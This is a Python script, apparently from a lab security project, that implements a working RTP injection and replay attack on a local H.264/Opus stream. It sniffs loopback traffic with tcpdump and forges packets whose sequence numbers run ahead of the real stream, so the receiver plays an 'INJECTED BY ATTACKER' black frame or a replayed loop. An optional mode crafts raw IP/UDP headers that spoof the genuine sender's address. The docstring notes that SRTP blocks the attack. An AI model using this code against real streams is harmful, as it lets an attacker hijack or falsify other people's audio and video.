"""
RTP injection / replay attack (security extension). For the lab only: it attacks our own stream on 127.0.0.1.

Plain RTP has no authentication: the receiver accepts any UDP packet whose header looks right.
The attacker
  1. listens to the traffic on lo0 (tcpdump) and records the first 3 seconds of each stream,
  2. then sends forged packets with sequence numbers a little AHEAD of the real stream.
     The forged packet reaches the receiver first. When the real packet with the same sequence
     number arrives, the jitter buffer drops it as a duplicate, so the forged one is played instead.
  3. The forged packets carry the attacker's own content (with sequence numbers and timestamps
     that fit the live stream):
       --content black   (default) a black picture with the text "INJECTED BY ATTACKER" and silence,
                          encoded with the same codecs (H.264 / Opus) by a small GStreamer pipeline
       --content replay  the first 3 s of the real stream again and again
     The viewer sees and hears the attacker's content instead of the live stream.

--spoof: the forged packets also carry the REAL sender's source IP and UDP port (raw socket,
needs sudo). Without it, GStreamer's rtpbin drops them: it binds each SSRC to the address it first
came from (RFC 3550 collision/loop detection). With a spoofed address that check is passed.

With SRTP the same packets fail the authentication check (the tag covers the header with the
sequence number, and the attacker has no key), so srtpdec drops them before the jitter buffer.

Usage:  python3 scripts/attack_rtp.py --seconds 20 [--target video|audio|both]
        sudo python3 scripts/attack_rtp.py --seconds 20 --spoof
Needs tcpdump on lo0 (works without sudo on this Mac, see env check T11).
"""
import argparse
import socket
import struct
import subprocess
import threading
import time

PORTS = {"video": 5000, "audio": 5002}
AHEAD = {"video": (5, 60), "audio": (2, 15)}    # forge this many sequence numbers ahead
RECORD_SECONDS = 3
FORGED_IP_ID = 0x7A7A
GST_LAUNCH = "/opt/homebrew/bin/gst-launch-1.0"      # IP id of our spoofed packets, so the sniffer can skip them


class Stream:
    """What the attacker has learned about one RTP stream."""
    def __init__(self):
        self.ssrc = None
        self.pt = None
        self.src = None          # (ip, port) the real sender uses
        self.seq = None          # newest real sequence number seen
        self.ts = None           # its RTP timestamp
        self.recording = []      # (ts, marker, payload): what the attacker will play
        self.record_from_stream = True
        self.record_until = None
        self.frames = None       # the attacker's content, grouped into frames
        self.frame_index = 0
        self.next_seq = None     # next sequence number / timestamp the attacker will use
        self.next_ts = None
        self.frames_seen = 0     # to learn how many packets per frame the real stream sends
        self.packets_seen = 0
        self.sent = 0


def read_exactly(f, n):
    data = b""
    while len(data) < n:
        chunk = f.read(n - len(data))
        if not chunk:
            raise EOFError
        data += chunk
    return data


def sniff(streams, own_port, stop):
    """Read packets from tcpdump (pcap on stdout) and update what we know about each stream."""
    flt = "udp and (dst port 5000 or dst port 5002) and not src port %d" % own_port
    # --immediate-mode: hand over every packet at once (otherwise macOS delivers them in batches)
    tcp = subprocess.Popen(["tcpdump", "-i", "lo0", "--immediate-mode", "-U", "-n", "-w", "-", flt],
                           stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, bufsize=0)
    f = tcp.stdout
    try:
        read_exactly(f, 24)                               # pcap global header
        while not stop.is_set():
            _s, _us, caplen, _len = struct.unpack("<IIII", read_exactly(f, 16))
            frame = read_exactly(f, caplen)
            ip = frame[4:]                                # lo0: 4-byte loopback header
            if struct.unpack("!H", ip[4:6])[0] == FORGED_IP_ID:
                continue                                  # one of our own spoofed packets
            udp = ip[(ip[0] & 0x0F) * 4:]
            rtp = udp[8:]
            if len(rtp) < 12 or (rtp[0] >> 6) != 2:
                continue
            kind = "video" if struct.unpack("!H", udp[2:4])[0] == 5000 else "audio"
            s = streams[kind]
            s.pt = rtp[1] & 0x7F
            s.seq = struct.unpack("!H", rtp[2:4])[0]
            ts = struct.unpack("!I", rtp[4:8])[0]
            if ts != s.ts:
                s.frames_seen += 1
            s.packets_seen += 1
            s.ts = ts
            s.ssrc = struct.unpack("!I", rtp[8:12])[0]
            s.src = (socket.inet_ntoa(ip[12:16]), struct.unpack("!H", udp[0:2])[0])
            if s.record_until is None:
                s.record_until = time.time() + RECORD_SECONDS
            if s.record_from_stream and time.time() < s.record_until:
                s.recording.append((s.ts, rtp[1] & 0x80, rtp[12:]))
    except EOFError:
        pass
    finally:
        tcp.terminate()


def generate_content(kind, seconds=3):
    """Encode the attacker's own content with GStreamer and collect the RTP packets it makes.
    Returns a list of (rtp timestamp, marker bit, payload), like a recording."""
    rx = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    rx.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 4 * 1024 * 1024)
    rx.bind(("127.0.0.1", 0))
    rx.settimeout(1.5)
    port = rx.getsockname()[1]
    if kind == "video":
        pipe = ("videotestsrc pattern=black num-buffers=%d "
                "! video/x-raw,width=640,height=480,framerate=30/1 "
                "! textoverlay text=\"INJECTED BY ATTACKER\" font-desc=\"Sans Bold 28\" "
                "valignment=center halignment=center "
                "! x264enc tune=zerolatency speed-preset=ultrafast key-int-max=15 bitrate=1000 "
                "! rtph264pay config-interval=-1 pt=96 mtu=1400 " % (seconds * 30))
    else:
        pipe = ("audiotestsrc wave=silence samplesperbuffer=960 num-buffers=%d "
                "! audio/x-raw,rate=48000,channels=2 ! opusenc bitrate=64000 frame-size=20 "
                "! rtpopuspay pt=111 " % (seconds * 50))
    pipe += "! udpsink host=127.0.0.1 port=%d" % port
    proc = subprocess.Popen(GST_LAUNCH + " " + pipe, shell=True,
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    packets = []
    try:
        while True:
            rtp = rx.recv(2048)
            packets.append((struct.unpack("!I", rtp[4:8])[0], rtp[1] & 0x80, rtp[12:]))
    except socket.timeout:
        pass
    proc.wait()
    return packets


class Sender:
    """Sends forged RTP either from our own UDP socket or with a spoofed source (raw socket)."""
    def __init__(self, spoof, own_sock):
        self.spoof = spoof
        self.own = own_sock
        if spoof:
            # Tested on this Mac (spoof_test.py): a raw UDP socket with IP_HDRINCL works,
            # an IPPROTO_RAW socket or a BPF write on lo0 does not.
            self.raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            self.raw.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            self.host_order = self.find_byte_order()

    def ip_udp(self, src, dst, payload, host_order):
        """IPv4 + UDP header written by hand. On macOS a raw socket wants ip_len/ip_off
        in host byte order (old BSD rule); find_byte_order() checks which one works."""
        total = 20 + 8 + len(payload)
        fmt_len = "<H" if host_order else "!H"
        ip = (struct.pack("!BB", 0x45, 0) + struct.pack(fmt_len, total)
              + struct.pack("!H", FORGED_IP_ID) + struct.pack(fmt_len, 0)
              + struct.pack("!BBH", 64, socket.IPPROTO_UDP, 0)      # checksum: filled by the kernel
              + socket.inet_aton(src[0]) + socket.inet_aton(dst[0]))
        udp = struct.pack("!HHHH", src[1], dst[1], 8 + len(payload), 0)  # UDP checksum 0 = none
        return ip + udp + payload

    def find_byte_order(self):
        test = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        test.bind(("127.0.0.1", 0))
        test.settimeout(0.3)
        dst = ("127.0.0.1", test.getsockname()[1])
        for host_order in (True, False):
            try:
                self.raw.sendto(self.ip_udp(("127.0.0.1", 4242), dst, b"probe", host_order), dst)
                data, addr = test.recvfrom(100)
                if data == b"probe" and addr[1] == 4242:
                    print("[attack] spoofing works (%s byte order)" % ("host" if host_order else "network"),
                          flush=True)
                    return host_order
            except OSError as e:
                print("[attack] spoof test (%s byte order) failed: %s"
                      % ("host" if host_order else "network", e), flush=True)
        raise SystemExit("[attack] cannot send spoofed packets on this machine")

    def send(self, data, src, dst):
        if self.spoof:
            self.raw.sendto(self.ip_udp(src, dst, data, self.host_order), dst)
        else:
            self.own.sendto(data, dst)


def seq_diff(a, b):
    """a - b for 16-bit sequence numbers (handles the wrap at 65535)."""
    d = (a - b) & 0xFFFF
    return d - 65536 if d > 32767 else d


def make_frames(recording):
    """Group packets into frames: packets of one frame share the same RTP timestamp."""
    frames, last_ts = [], None
    for ts, marker, payload in recording:
        if ts != last_ts:
            frames.append([])
            last_ts = ts
        frames[-1].append((marker, payload))
    return frames


# An H.264 "filler data" NAL unit (type 12). Decoders ignore it. The attacker uses it to send as
# many packets per frame as the real stream does, so its sequence numbers keep pace with the real
# ones while its timestamps stay on the live timeline.
H264_FILLER = bytes([0x0C]) + b"\xff" * 100 + b"\x80"


def forge(sender, kind, s):
    """Send the attacker's frames with sequence numbers AHEAD of the real stream."""
    if s.seq is None or not s.recording or s.frames_seen < 10:
        return
    if s.frames is None:
        s.frames = make_frames(s.recording)
    step = 3000 if kind == "video" else 960            # RTP ticks per frame (30 fps / 20 ms)
    per_frame = max(1, round(s.packets_seen / s.frames_seen))   # real packets per frame
    lo, hi = AHEAD[kind]
    if s.next_seq is None or seq_diff(s.next_seq, s.seq) < lo:
        # start, or the real stream caught up with us: jump ahead again
        s.next_seq = (s.seq + lo) & 0xFFFF
        s.next_ts = (s.ts + step * (lo // per_frame + 1)) & 0xFFFFFFFF
    while seq_diff(s.next_seq, s.seq) < hi:
        frame = s.frames[s.frame_index % len(s.frames)]
        s.frame_index += 1
        packets = [(0, payload) for _m, payload in frame]
        if kind == "video" and s.pt == 96:
            packets += [(0, H264_FILLER)] * max(0, per_frame - len(packets))
        packets[-1] = (0x80, packets[-1][1])            # marker bit on the last packet of the frame
        for marker, payload in packets:
            header = struct.pack("!BBHII", 0x80, marker | s.pt, s.next_seq, s.next_ts, s.ssrc)
            sender.send(header + payload, s.src, ("127.0.0.1", PORTS[kind]))
            s.next_seq = (s.next_seq + 1) & 0xFFFF
            s.sent += 1
        s.next_ts = (s.next_ts + step) & 0xFFFFFFFF


def main():
    p = argparse.ArgumentParser(description="RTP injection/replay attack on our own stream (lab only)")
    p.add_argument("--seconds", type=float, default=20)
    p.add_argument("--target", choices=["video", "audio", "both"], default="both")
    p.add_argument("--spoof", action="store_true", help="fake the real sender's source address (sudo)")
    p.add_argument("--content", choices=["black", "replay"], default="black")
    args = p.parse_args()
    kinds = ["video", "audio"] if args.target == "both" else [args.target]

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("127.0.0.1", 0))
    sender = Sender(args.spoof, sock)
    streams = {"video": Stream(), "audio": Stream()}
    if args.content == "black":
        for k in kinds:
            streams[k].recording = generate_content(k)
            streams[k].record_from_stream = False
            print("[attack] %s: %d packets of attacker content encoded" % (k, len(streams[k].recording)),
                  flush=True)
    stop = threading.Event()
    threading.Thread(target=sniff, args=(streams, sock.getsockname()[1], stop), daemon=True).start()

    print("[attack] sniffing lo0 ...", flush=True)
    time.sleep(RECORD_SECONDS + 1)
    for k in kinds:
        s = streams[k]
        if s.ssrc is None:
            print("[attack] no %s stream seen" % k, flush=True)
        else:
            print("[attack] %s: ssrc=0x%08x pt=%d seq=%d from %s:%d"
                  % (k, s.ssrc, s.pt, s.seq, s.src[0], s.src[1]), flush=True)

    print("[attack] injecting %s for %.0f s%s"
          % ("a black picture + silence" if args.content == "black" else "the recorded loop",
             args.seconds, " with SPOOFED source address" if args.spoof else ""), flush=True)
    start = time.time()
    print("[attack] injection_start %.3f" % start, flush=True)    # exact window for the analysis
    end = start + args.seconds
    while time.time() < end:
        for k in kinds:
            forge(sender, k, streams[k])
        time.sleep(0.002)
    stop.set()
    print("[attack] injection_end %.3f" % time.time(), flush=True)
    for k in kinds:
        print("[attack] %s: %d forged packets sent" % (k, streams[k].sent), flush=True)
    if not any(streams[k].sent for k in kinds):
        raise SystemExit("[attack] FAILED: no forged packet was sent")


if __name__ == "__main__":
    main()
